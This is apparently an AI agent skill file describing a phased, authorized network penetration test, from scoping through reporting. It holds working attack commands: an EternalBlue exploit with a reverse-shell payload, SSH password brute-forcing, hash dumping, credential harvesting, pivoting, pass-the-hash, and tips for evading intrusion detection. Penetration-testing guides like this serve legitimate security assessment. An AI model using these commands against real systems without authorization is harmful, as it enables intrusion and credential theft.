---
name: network-penetration-testing
description: "Structured network infrastructure pentest — host discovery, port scanning, service exploitation, lateral movement, and reporting for authorized engagements."
category: security
risk: offensive
source: community
date_added: "2026-03-05"
---

# Network Penetration Testing

> ⚠️ **AUTHORIZED USE ONLY** — This skill contains network penetration testing techniques that must only be used against networks and systems for which you have explicit written authorization. Unauthorized use is illegal and unethical. Always operate within a defined scope and rules of engagement.

## Overview

A structured methodology for authorized network infrastructure penetration testing — covering scope definition, host discovery, port/service enumeration, vulnerability identification, exploitation, post-exploitation lateral movement, and professional reporting. Distinct from web application testing, this skill focuses on network devices (routers, switches, firewalls), services (SMB, SSH, SNMP, RDP), and network-layer attack paths.

## When to Use This Skill

- Use when conducting an authorized internal network penetration test
- Use when assessing a specific network segment (e.g., DMZ, corporate LAN, OT network)
- Use when validating network segmentation and firewall rule effectiveness
- Use when performing infrastructure-layer assessments as part of a broader pentest engagement

## Prerequisites

Before starting, confirm:
- [ ] Written authorization from system owner (scope document signed)
- [ ] Defined IP ranges in scope (and explicitly out-of-scope)
- [ ] Emergency contact for network owner if critical system disruption occurs
- [ ] Agreed upon test window and notification requirements
- [ ] Rules of engagement: destructive tests permitted? (DoS, exploitation of critical services)

## How It Works

### Phase 1: Scope Definition & Pre-Engagement

```bash
# Define scope in a targets file
cat > scope.txt << 'EOF'
# In-scope IP ranges
192.168.1.0/24
10.0.10.0/24
172.16.0.5

# Out-of-scope (DO NOT TOUCH)
# 10.0.0.1  (Production gateway)
EOF

# Validate targets are in scope before scanning
prips 192.168.1.0/24  # List all IPs in range
```

### Phase 2: Host Discovery

Start with low-noise techniques before active scanning.

```bash
# Passive: ARP scan (same subnet only)
arp-scan -l
netdiscover -r 192.168.1.0/24

# Active: ICMP ping sweep
nmap -sn 192.168.1.0/24 -oG ping_sweep.txt
grep "Up" ping_sweep.txt | awk '{print $2}' > live_hosts.txt

# Faster large-network discovery
masscan -p80,443,22,21,3389 192.168.1.0/24 --rate=1000 -oG masscan.txt

# Stealth SYN scan (root required)
nmap -sS -T2 -iL live_hosts.txt -oN syn_sweep.txt
```

### Phase 3: Port & Service Enumeration

```bash
# Full port scan on confirmed live hosts
nmap -p- -T4 --min-rate 3000 -iL live_hosts.txt -oN allports.txt

# Service version detection + default scripts on open ports
nmap -sC -sV -p$(grep "open" allports.txt | awk -F/ '{print $1}' | tr '\n' ',') \
  -iL live_hosts.txt -oN service_scan.txt

# OS detection
nmap -O -iL live_hosts.txt -oN os_detection.txt

# UDP scan (top 100 UDP ports)
nmap -sU --top-ports 100 -iL live_hosts.txt -oN udp_scan.txt
```

### Phase 4: Service-Specific Enumeration

```bash
# === SMB (port 445) ===
enum4linux -a <target>
smbclient -L //<target> -N  # Null session share listing
smbmap -H <target>           # Check share permissions
crackmapexec smb <target> --shares

# Check for EternalBlue (MS17-010)
nmap -p445 --script smb-vuln-ms17-010 <target>

# === SNMP (port 161 UDP) ===
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt <target>
snmpwalk -c public -v1 <target>           # Walk public community
snmpwalk -c public -v2c <target> 1.3.6.1  # Full MIB walk

# === SSH (port 22) ===
nmap -p22 --script ssh-auth-methods <target>
ssh-audit <target>  # Check supported algorithms and vulnerabilities

# === RDP (port 3389) ===
nmap -p3389 --script rdp-enum-encryption,rdp-vuln-ms12-020 <target>

# === FTP (port 21) ===
nmap -p21 --script ftp-anon,ftp-bounce,ftp-syst <target>

# === MSSQL (port 1433) ===
nmap -p1433 --script ms-sql-info,ms-sql-empty-password <target>

# === NFS (port 2049) ===
showmount -e <target>
nmap -p111,2049 --script nfs-ls,nfs-showmount,nfs-statfs <target>
```

### Phase 5: Vulnerability Identification

```bash
# Automated vulnerability scanning
# OpenVAS / Greenbone (comprehensive)
# gvm-cli --gmp-username admin --gmp-password password socket --xml "<get_scanners/>"

# Nmap NSE vulnerability scripts
nmap -p445 --script "smb-vuln-*" <target>
nmap -p80,443 --script "http-vuln-*" <target>
nmap --script vuln -iL live_hosts.txt -oN vuln_scan.txt

# Check for default credentials
medusa -H live_hosts.txt -u admin -P /usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-100.txt -M ssh
hydra -L users.txt -P passwords.txt ssh://<target>

# Metasploit auxiliary scanners
msfconsole -q
msf> use auxiliary/scanner/smb/smb_ms17_010
msf> set RHOSTS file:live_hosts.txt
msf> run
```

### Phase 6: Exploitation

> Confirm with client before exploiting — some rules of engagement require notification.

```bash
# === MS17-010 (EternalBlue) ===
msfconsole
msf> use exploit/windows/smb/ms17_010_eternalblue
msf> set RHOSTS <target>
msf> set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf> set LHOST <your-ip>
msf> exploit

# === Weak/Default SSH Credentials ===
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://<target>
hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt \
      -P /usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-100.txt \
      ssh://<target>

# === SNMP Community String → Credential Exposure ===
snmpwalk -c <community> -v2c <target> 1.3.6.1.4.1  # Vendor OIDs
# Extract usernames/configs from SNMP if enabled on network devices

# === Anonymous FTP ===
ftp <target>
# Username: anonymous | Password: (empty or email)
```

### Phase 7: Post-Exploitation & Lateral Movement

```bash
# === Meterpreter post-exploitation ===
meterpreter> sysinfo
meterpreter> getuid
meterpreter> hashdump           # Extract local password hashes
meterpreter> run post/multi/recon/local_exploit_suggester
meterpreter> run post/windows/gather/enum_shares
meterpreter> run post/windows/gather/credentials/credential_collector

# === Network pivoting through compromised host ===
# Route traffic through meterpreter session
msf> use post/multi/manage/autoroute
msf> set SESSION <id>
msf> run
# Now scan internal network through pivot
msf> use auxiliary/scanner/portscan/tcp
msf> set RHOSTS 10.10.10.0/24
msf> run

# === Pass-the-Hash (Windows) ===
crackmapexec smb 10.10.10.0/24 -u Administrator \
  -H <NTLM_hash> --shares
```

### Phase 8: Reporting

```markdown
# Network Penetration Test Report

**Client:** <name>
**Engagement dates:** <start> – <end>
**Tester:** <name>
**Scope:** <IP ranges>

## Executive Summary
[2-3 sentences: overall risk level, most critical finding, key recommendation]

## Findings Summary

| ID | Title | Severity | CVSS | Host |
|---|---|---|---|---|
| NET-001 | EternalBlue (MS17-010) | Critical | 9.8 | 192.168.1.20 |
| NET-002 | SNMP Default Community String | High | 7.5 | 192.168.1.1 |
| NET-003 | Anonymous FTP Access | Medium | 5.3 | 192.168.1.15 |

## Detailed Findings

### NET-001: EternalBlue (MS17-010)
**Severity:** Critical | **CVSS:** 9.8
**Affected Host:** 192.168.1.20 (Windows Server 2008 R2)
**Description:** The host is vulnerable to EternalBlue, allowing unauthenticated remote code execution via SMB.
**Evidence:** [screenshot/command output]
**Remediation:** Apply MS17-010 security patch immediately. Disable SMBv1. Block SMB (445/TCP) at network boundaries.
**References:** CVE-2017-0144, https://support.microsoft.com/en-us/topic/ms17-010

## Attack Path Narrative
[Describe the full kill chain: initial access → privilege escalation → lateral movement → impact]

## Recommendations (Prioritized)
1. **Critical/Immediate:** Patch MS17-010 on all unpatched Windows hosts
2. **High/30 days:** Replace default SNMP community strings across all network devices
3. **Medium/90 days:** Disable anonymous FTP; require authentication

## Appendix: Technical Evidence
[Full command outputs, screenshots, captured hashes (redacted)]
```

## Best Practices

- ✅ Define scope in writing and verify every target is in scope before scanning
- ✅ Log all commands with timestamps during the engagement
- ✅ Use a dedicated testing VM/network interface to avoid polluting personal traffic
- ✅ Screenshot every significant finding for the report
- ✅ Rate-limit scans to avoid disrupting production services
- ❌ Don't exploit vulnerabilities on out-of-scope systems
- ❌ Don't run DoS-capable exploits unless explicitly authorized
- ❌ Don't store client credentials or sensitive data after the engagement
- ❌ Don't use automated exploitation tools blindly — verify the target is in scope first

## Common Pitfalls

- **Problem:** Masscan finds hosts that nmap doesn't (or vice versa)
  **Solution:** Use masscan for fast discovery, nmap for accurate service identification — they complement each other

- **Problem:** Scan traffic triggers IDS/IPS and gets blocked
  **Solution:** Use slower timing (-T2 or -T1), fragment packets, or coordinate with client to add testing IPs to allowlists

- **Problem:** No findings despite known old OS versions
  **Solution:** Check for host-based firewalls blocking probe packets; try from multiple source IPs

## Limitations

- This methodology covers network infrastructure; separate skills exist for web apps (`@web-security-testing`), Active Directory (`@active-directory-attacks`), and cloud (`@aws-penetration-testing`, `@cloud-penetration-testing`)
- Some techniques (EternalBlue, SMB relay) may crash unstable legacy systems — confirm with client before testing
- UDP service discovery is unreliable and slow; use `--top-ports` to focus on most common services

## Related Skills

- `@active-directory-attacks` — AD-specific exploitation after network-level access
- `@linux-privilege-escalation` — Escalation on Linux targets after initial access
- `@aws-penetration-testing` — Cloud network testing
- `@web-security-testing` — Web application layer testing
- `@mitre-attck-mapper` — Map findings to ATT&CK techniques
